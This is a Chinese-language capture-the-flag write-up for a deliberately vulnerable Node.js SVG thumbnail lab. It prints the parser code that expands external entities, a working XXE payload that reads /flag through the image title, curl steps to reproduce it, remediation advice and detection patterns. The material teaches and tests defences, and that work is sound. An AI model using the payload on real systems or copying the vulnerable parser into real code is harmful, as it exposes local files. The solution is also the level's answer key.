# WriteUp · 第 44 关 Lantern Cloud 缩略图生成

> 本文件是设计说明与解题记录，不进题面。

## 1. 关卡信息

| 项 | 值 |
|---|---|
| 系统 | Lantern Cloud（对象存储与后端服务控制台） |
| 关卡 | 44 缩略图生成 |
| 栈 | Node.js 22 / 原生 `http`，自建 SVG 元数据解析 |
| 镜像 | `upload-labs-next/lantern-44:1` |
| 端口 | 容器 8080，宿主 127.0.0.1:8144 |
| flag | `/flag`，`LAB_FLAG` 写入，444 |
| 目录 | `systems/lantern-cloud/levels/44-svg-thumb/` |
| 界面证据 | `docs/evidence/parse-dashboard.md` |

## 2. 环境与启动

```bash
cd systems/lantern-cloud/levels/44-svg-thumb
LAB_FLAG="flag{local_$(openssl rand -hex 16)}" docker compose -f docker/docker-compose.yaml up -d --build
curl -fsS http://127.0.0.1:8144/healthz   # ok
```

基座 `node:22-alpine`，共用 Lantern 外壳。容器只绑定 127.0.0.1，256 MB / 0.5 CPU，`no-new-privileges`。

## 3. 业务链路

1. `/`：缩略图列表与上传表单。显示原图对象、类型、尺寸、状态。
2. `POST /api/thumb`：上传 `image`，服务端读取尺寸与标题，生成缩略图记录，302 到详情页。可选 `?safe=1` 关闭实体展开（内部安全模式）。
3. `GET /thumb/<id>`：详情页。显示对象 ID、文件名、类型、尺寸、标题、状态、原图链接。
4. `GET /raw/<id>`：原图，按原类型返回。

## 4. 相关源码

### 4.1 实体收集与展开（`parseSvg`）

```js
const defRe = /<!ENTITY\s+([A-Za-z_][\w.-]*)\s+SYSTEM\s+["']([^"']+)["']\s*>/g;
while ((m = defRe.exec(raw))) entities.set(m[1], m[2]);
let text = raw;
if (expand) {
  for (const [name, target] of entities) {
    const value = resolveEntity(target);
    text = text.split('&' + name + ';').join(value);
  }
}
...
const titleM = /<title[^>]*>([\s\S]*?)<\/title>/i.exec(text);
```

`resolveEntity` 接受 `file:///flag`，去掉 `file://` 后 `fs.readFileSync`。展开后的 `<title>` 进入详情页。

### 4.2 页面输出

```js
<dt>标题</dt><dd>${esc(item.title || '—')}</dd>
```

标题经过 HTML 转义，但实体已经展开，flag 作为文本写入页面。

### 4.3 安全模式

```js
const expand = u.searchParams.get('safe') !== '1';
...
if (kind === 'svg') meta = parseSvg(file.data, expand);
```

`safe=1` 时不展开实体，标题保留 `&xxe;` 文本。

## 5. 根因

一句话：**SVG 解析器开启了外部实体展开，且把展开后的 `<title>` 内容写进详情页；`file://` 实体直接读取本地文件。**

三个条件：

1. SVG 是图片也是 XML，业务为了读尺寸/标题解析了 XML。
2. 解析器没有禁用外部实体（对应 libxmljs `noent:true` 一类配置）。
3. 解析结果（标题）被返回给用户。

## 6. 复现步骤

### 6.1 正常 SVG

```bash
cat > normal.svg <<'SVG'
<svg xmlns="http://www.w3.org/2000/svg" width="320" height="180">
  <title>秋季新品</title>
  <rect width="320" height="180" fill="#0c5582"/>
</svg>
SVG
curl -i -F "image=@normal.svg;type=image/svg+xml;filename=normal.svg" \
  http://127.0.0.1:8144/api/thumb
# 302 /thumb/img-1001
curl -sS http://127.0.0.1:8144/thumb/img-1001
# 320 × 180，标题「秋季新品」
```

### 6.2 负对照

```bash
printf 'just notes\n' > notes.txt
curl -i -F "image=@notes.txt;type=text/plain;filename=notes.txt" \
  http://127.0.0.1:8144/api/thumb
# 302 /?error=type
```

普通 SVG（无实体）详情页不含 flag。

### 6.3 预期链

```bash
cat > season.svg <<'SVG'
<?xml version="1.0" encoding="UTF-8"?>
<!DOCTYPE svg [ <!ENTITY xxe SYSTEM "file:///flag"> ]>
<svg xmlns="http://www.w3.org/2000/svg" width="64" height="64">
  <title>&xxe;</title>
</svg>
SVG
curl -i -F "image=@season.svg;type=image/svg+xml;filename=season.svg" \
  http://127.0.0.1:8144/api/thumb
# 302 /thumb/img-1003
curl -sS http://127.0.0.1:8144/thumb/img-1003
# 标题：flag{...}
```

### 6.4 安全模式负例

```bash
curl -i -F "image=@season.svg;type=image/svg+xml;filename=season-safe.svg" \
  'http://127.0.0.1:8144/api/thumb?safe=1'
# 302 /thumb/img-1004
curl -sS http://127.0.0.1:8144/thumb/img-1004
# 标题：&xxe;（不展开）
```

### 6.5 失败分支

- 非图片扩展名：`error=type`，不入库。
- 不触发实体：标题为普通文本。
- `safe=1`：不读 `/flag`。
- 实体目标不存在：标题为空，不报 500（`resolveEntity` 返回空串）。

## 7. flag 获取与验证

```
[4] 预期链：SVG 外部实体展开
  ok   带外部实体的 SVG 上传成功
  ok   详情页标题展开外部实体并返回目标内容
  ok   尺寸字段仍正常解析
[5] 安全模式反例
  ok   安全模式仍接收图片
  ok   安全模式不展开外部实体
  ok   安全模式保留实体引用文本
```

### 验证与结果

`checks/solve.sh` 覆盖 21 项断言：

| 段 | 覆盖 |
|---|---|
| [1] 正常业务 | SVG 上传、宽高、标题、列表、原图 |
| [2] 反例 | 非图片拒绝、不落列表、普通 SVG 不含 flag |
| [3] 无剧透 | 3 个页面/资源关键词扫描 |
| [4] 预期链 | 外部实体 SVG、标题展开 flag、尺寸仍正常 |
| [5] 安全模式 | 接收图片、不展开实体、保留实体文本 |
| [6] 重置 | down -v 后列表归零、正常上传仍成立 |

复跑：

```bash
LAB_PORT=18144 bash systems/lantern-cloud/levels/44-svg-thumb/checks/solve.sh
```

## 8. 修复建议

1. **禁用外部实体**：解析 SVG 时关闭 DTD/外部实体（libxmljs `noent:false`、`dtdload:false`、`resolveExternals:false`；lxml `resolve_entities=False`；Python `defusedxml`）。
2. **不解析不可信 XML**：读尺寸可用安全的 SVG 光栅化库或正则读取 `width`/`height`，不展开实体。
3. **限制协议**：即使需要实体，也只允许内部预定义实体；禁止 `file://`、`http://`、`php://` 等。
4. **隔离处理进程**：缩略图处理放入低权限容器，文件系统只读，flag 不在处理进程可读范围。
5. **输出编码**：标题等解析结果按文本输出，并限制长度。
6. **审计**：SVG 中出现 `<!ENTITY`、`SYSTEM`、`file://` 时告警。

## 9. 与真实来源的差异声明

- 机制来源：libxmljs `noent:true` 外部实体展开一类问题；PLAN 的 44 关参考了 Grav CVE-2026-56701 / CVE-2026-11112。核对后：CVE-2026-11112 属 Chrome Chromoting，不能作为 SVG XXE 依据；CVE-2026-56701 是 Grav 的 PHP `simplexml_load_string`，与本关 Node 栈不同。
- 本关是**自建 Node SVG 解析器**，不是 libxmljs 或 Grav 源码复现；没有安装 libxmljs，也没有复现某个 CVE。`safe=1` 是内部负对照开关，不在题面提示。
- 界面按 Parse Dashboard 源码布局与色值自建，不使用 Parse 商标或素材。
- 报告中的 CVE 版本、影响范围只作背景，不写进题面。

## 10. 检测与防御视角

- 上传的 SVG 中出现 `<!DOCTYPE`、`<!ENTITY`、`SYSTEM`、`file://`、`http://` 等特征。
- 缩略图处理进程读取 `/flag`、`/etc/passwd` 等非图片路径；用 seccomp/只读文件系统限制。
- 处理结果页面出现异常长标题或本地文件内容。
